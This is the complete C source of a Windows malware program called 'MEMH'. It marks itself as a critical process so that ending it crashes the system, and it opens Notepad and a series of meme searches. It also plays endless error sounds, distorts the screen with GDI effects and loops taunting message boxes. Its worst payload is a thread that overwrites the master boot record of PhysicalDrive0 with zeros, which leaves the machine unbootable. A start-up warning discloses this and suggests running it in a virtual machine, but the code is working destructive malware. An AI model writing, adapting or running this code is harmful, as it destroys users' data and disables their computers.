#include <Windows.h>
#include <shellapi.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "Shell32.lib")

// MinGW-compatible function-pointer definition.
typedef VOID (WINAPI *RtlSetProcessIsCritical)(
	IN BOOLEAN NewValue,
	OUT PBOOLEAN OldValue,
	IN BOOLEAN IsWinlogon
);

BOOL EnablePriv(LPCSTR lpszPriv)
{
	HANDLE hToken;
	LUID luid;
	TOKEN_PRIVILEGES tkprivs;

	ZeroMemory(&tkprivs, sizeof(tkprivs));

	if (!OpenProcessToken(
		GetCurrentProcess(),
		TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
		&hToken))
	{
		return FALSE;
	}

	if (!LookupPrivilegeValueA(NULL, lpszPriv, &luid))
	{
		CloseHandle(hToken);
		return FALSE;
	}

	tkprivs.PrivilegeCount = 1;
	tkprivs.Privileges[0].Luid = luid;
	tkprivs.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

	BOOL bRet = AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tkprivs,
		sizeof(tkprivs),
		NULL,
		NULL
	);

	CloseHandle(hToken);
	return bRet;
}

BOOL ProtectProcess()
{
	HMODULE hDLL;
	RtlSetProcessIsCritical fSetCritical;

	hDLL = LoadLibraryA("ntdll.dll");

	if (hDLL != NULL)
	{
		EnablePriv(SE_DEBUG_NAME);

		fSetCritical = (RtlSetProcessIsCritical)GetProcAddress(
			hDLL,
			"RtlSetProcessIsCritical"
		);

		if (!fSetCritical)
		{
			return FALSE;
		}

		// Mark this program as a critical Windows process.
		fSetCritical(1, 0, 0);
		return TRUE;
	}

	return FALSE;
}

void OpenNotepadWithMessage()
{
	char tempPath[MAX_PATH] = { 0 };
	char filePath[MAX_PATH] = { 0 };
	char parameters[MAX_PATH + 3] = { 0 };

	DWORD pathLength = GetTempPathA(MAX_PATH, tempPath);

	if (pathLength == 0 || pathLength > MAX_PATH)
	{
		ShellExecuteA(
			NULL,
			"open",
			"notepad.exe",
			NULL,
			NULL,
			SW_SHOW
		);

		return;
	}

	if (GetTempFileNameA(tempPath, "mem", 0, filePath) == 0)
	{
		ShellExecuteA(
			NULL,
			"open",
			"notepad.exe",
			NULL,
			NULL,
			SW_SHOW
		);

		return;
	}

	HANDLE file = CreateFileA(
		filePath,
		GENERIC_WRITE,
		0,
		NULL,
		CREATE_ALWAYS,
		FILE_ATTRIBUTE_NORMAL,
		NULL
	);

	if (file != INVALID_HANDLE_VALUE)
	{
		const char text[] = "HA-HA!";
		DWORD written = 0;

		WriteFile(
			file,
			text,
			(DWORD)(sizeof(text) - 1),
			&written,
			NULL
		);

		CloseHandle(file);
	}

	// Add quotation marks in case the path contains spaces.
	wsprintfA(parameters, "\"%s\"", filePath);

	ShellExecuteA(
		NULL,
		"open",
		"notepad.exe",
		parameters,
		NULL,
		SW_SHOW
	);
}

void OpenWebsite(LPCSTR address)
{
	ShellExecuteA(
		NULL,
		"open",
		address,
		NULL,
		NULL,
		SW_SHOWNORMAL
	);
}

void OpenWebsites()
{
	static const char* websites[] =
	{
		"https://www.google.com/search?q=rick+astley+is+everywhere",
		"https://www.google.com/search?q=is+rickroll+the+best+meme+ever",
		"https://www.google.com/search?q=harambe+meme+2016",
		"https://www.google.com/search?q=damn+daniel+meme",
		"https://www.google.com/search?q=dat+boi+meme",
		"https://www.google.com/search?q=pokemon+go+memes+2016",
		"https://www.google.com/search?q=PPAP+pen+pineapple+apple+pen",
		"https://www.google.com/search?q=confused+mr+krabs+meme",
		"https://www.google.com/search?q=spongebob+caveman+meme",
		"https://www.google.com/search?q=MLG+memes+2016",
		"https://www.google.com/search?q=nyan+cat+meme",
		"https://www.google.com/search?q=we+are+number+one+meme",
		"https://www.google.com/search?q=top+10+memes+of+2016"
	};

	const int websiteCount =
		(int)(sizeof(websites) / sizeof(websites[0]));

	for (int i = 0; i < websiteCount; i++)
	{
		OpenWebsite(websites[i]);

		// Give the browser time to open each tab.
		Sleep(350);
	}
}

// Plays Windows error, warning, information, and question sounds.
DWORD WINAPI errorsounds(LPVOID lpstart)
{
	static const UINT sounds[] =
	{
		MB_ICONERROR,
		MB_ICONWARNING,
		MB_ICONASTERISK,
		MB_ICONQUESTION
	};

	const int soundCount =
		(int)(sizeof(sounds) / sizeof(sounds[0]));

	while (true)
	{
		MessageBeep(sounds[rand() % soundCount]);

		// Wait between 350 and 949 milliseconds.
		Sleep(350 + (rand() % 600));
	}

	return 0;
}

// Overwrites the first 512 bytes of PhysicalDrive0.
DWORD WINAPI mbr(LPVOID lpstart)
{
	char mbrData[512];
	ZeroMemory(&mbrData, sizeof(mbrData));

	HANDLE MBR = CreateFileW(
		L"\\\\.\\PhysicalDrive0",
		GENERIC_ALL,
		FILE_SHARE_READ | FILE_SHARE_WRITE,
		NULL,
		OPEN_EXISTING,
		0,
		NULL
	);

	if (MBR != INVALID_HANDLE_VALUE)
	{
		DWORD written = 0;

		WriteFile(
			MBR,
			mbrData,
			512,
			&written,
			NULL
		);

		CloseHandle(MBR);
	}

	return 0;
}

DWORD WINAPI message(LPVOID lpstart)
{
	while (true)
	{
		MessageBoxW(
			NULL,
			L"HA-HA! YOUR PC IS DOOMED BY MEMH!",
			L"Nelson Muntz",
			MB_SYSTEMMODAL | MB_OK | MB_ICONWARNING
		);

		Sleep(10000);
	}

	return 0;
}

DWORD WINAPI colours(LPVOID lpstart)
{
	int xs = GetSystemMetrics(SM_CXSCREEN);
	int ys = GetSystemMetrics(SM_CYSCREEN);

	while (true)
	{
		HWND upWnd = GetForegroundWindow();
		HDC upHdc = GetDC(upWnd);
		HDC desktop = GetDC(NULL);

		if (upHdc != NULL && desktop != NULL)
		{
			BitBlt(
				desktop,
				-1,
				1,
				xs,
				ys,
				upHdc,
				2,
				2,
				0x999999
			);
		}

		if (upHdc != NULL)
		{
			ReleaseDC(upWnd, upHdc);
		}

		if (desktop != NULL)
		{
			ReleaseDC(NULL, desktop);
		}

		Sleep(500);
	}

	return 0;
}

DWORD WINAPI glitches(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);

	int x = GetSystemMetrics(SM_CXSCREEN);
	int y = GetSystemMetrics(SM_CYSCREEN);

	while (true)
	{
		if (hdc != NULL && x > 400 && y > 400)
		{
			int x1 = rand() % (x - 400);
			int y1 = rand() % (y - 400);
			int x2 = rand() % (x - 400);
			int y2 = rand() % (y - 400);
			int w = rand() % 400;
			int h = rand() % 400;

			BitBlt(
				hdc,
				x1,
				y1,
				w,
				h,
				hdc,
				x2,
				y2,
				SRCCOPY
			);
		}

		Sleep(150);
	}

	return 0;
}

DWORD WINAPI tunnel(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);
	RECT rect;
	HWND hwnd = GetDesktopWindow();

	while (true)
	{
		if (hdc != NULL && GetWindowRect(hwnd, &rect))
		{
			int width = rect.right - rect.left;
			int height = rect.bottom - rect.top;

			if (width > 50 && height > 50)
			{
				StretchBlt(
					hdc,
					25,
					25,
					width - 50,
					height - 50,
					hdc,
					0,
					0,
					width,
					height,
					SRCCOPY
				);
			}
		}

		Sleep(100);
	}

	return 0;
}

DWORD WINAPI invers(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);

	int x = GetSystemMetrics(SM_CXSCREEN);
	int y = GetSystemMetrics(SM_CYSCREEN);

	while (true)
	{
		if (hdc != NULL)
		{
			BitBlt(
				hdc,
				0,
				0,
				x,
				y,
				hdc,
				0,
				0,
				NOTSRCCOPY
			);
		}

		Sleep(2000);
	}

	return 0;
}

DWORD WINAPI drawwarning(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);

	int x = GetSystemMetrics(SM_CXSCREEN);
	int y = GetSystemMetrics(SM_CYSCREEN);

	while (true)
	{
		if (hdc != NULL && x > 0 && y > 0)
		{
			DrawIcon(
				hdc,
				rand() % x,
				rand() % y,
				LoadIcon(NULL, IDI_WARNING)
			);
		}

		Sleep(100);
	}

	return 0;
}

DWORD WINAPI drawerror(LPVOID lpstart)
{
	HDC hdc = GetDC(NULL);
	POINT pt;

	while (true)
	{
		if (hdc != NULL && GetCursorPos(&pt))
		{
			DrawIcon(
				hdc,
				pt.x,
				pt.y,
				LoadIcon(NULL, IDI_HAND)
			);
		}

		Sleep(10);
	}

	return 0;
}

int WINAPI WinMain(
	HINSTANCE hInstance,
	HINSTANCE hPrevInstance,
	LPSTR lpCmdLine,
	int nCmdShow)
{
	srand((unsigned int)GetTickCount());

	int answer = MessageBoxA(
		NULL,
		"The software you just executed is considered malware.\n\n"
		"It opens Notepad and several Google searches.\n"
		"It plays system sounds and displays visual effects.\n"
		"It also overwrites the MBR on PhysicalDrive0.\n\n"
		"Back up your data and test it in a virtual machine.\n\n"
		"Do you want to continue?",
		"Warning!",
		MB_YESNO | MB_ICONWARNING
	);

	if (answer == IDYES)
	{
		DWORD introStart = GetTickCount();

		// Intro payloads.
		OpenNotepadWithMessage();
		OpenWebsites();

		// Start the main payloads approximately 20 seconds
		// after the intro began.
		DWORD elapsed = GetTickCount() - introStart;

		if (elapsed < 20000)
		{
			Sleep(20000 - elapsed);
		}

		ProtectProcess();

		// Start error sounds with the main payloads.
		CreateThread(NULL, 0, errorsounds, NULL, 0, NULL);

		// Start the MBR payload.
		CreateThread(NULL, 0, mbr, NULL, 0, NULL);
		Sleep(30000);

		CreateThread(NULL, 0, drawerror, NULL, 0, NULL);
		Sleep(30000);

		CreateThread(NULL, 0, message, NULL, 0, NULL);
		CreateThread(NULL, 0, drawwarning, NULL, 0, NULL);
		Sleep(30000);

		CreateThread(NULL, 0, invers, NULL, 0, NULL);
		Sleep(40000);

		CreateThread(NULL, 0, tunnel, NULL, 0, NULL);
		Sleep(50000);

		CreateThread(NULL, 0, glitches, NULL, 0, NULL);
		CreateThread(NULL, 0, colours, NULL, 0, NULL);

		// Keep the program and its payload threads running.
		Sleep(INFINITE);
	}
	else
	{
		MessageBoxA(
			NULL,
			"OK!",
			"MEMH",
			MB_OK
		);
	}

	return 0;
}
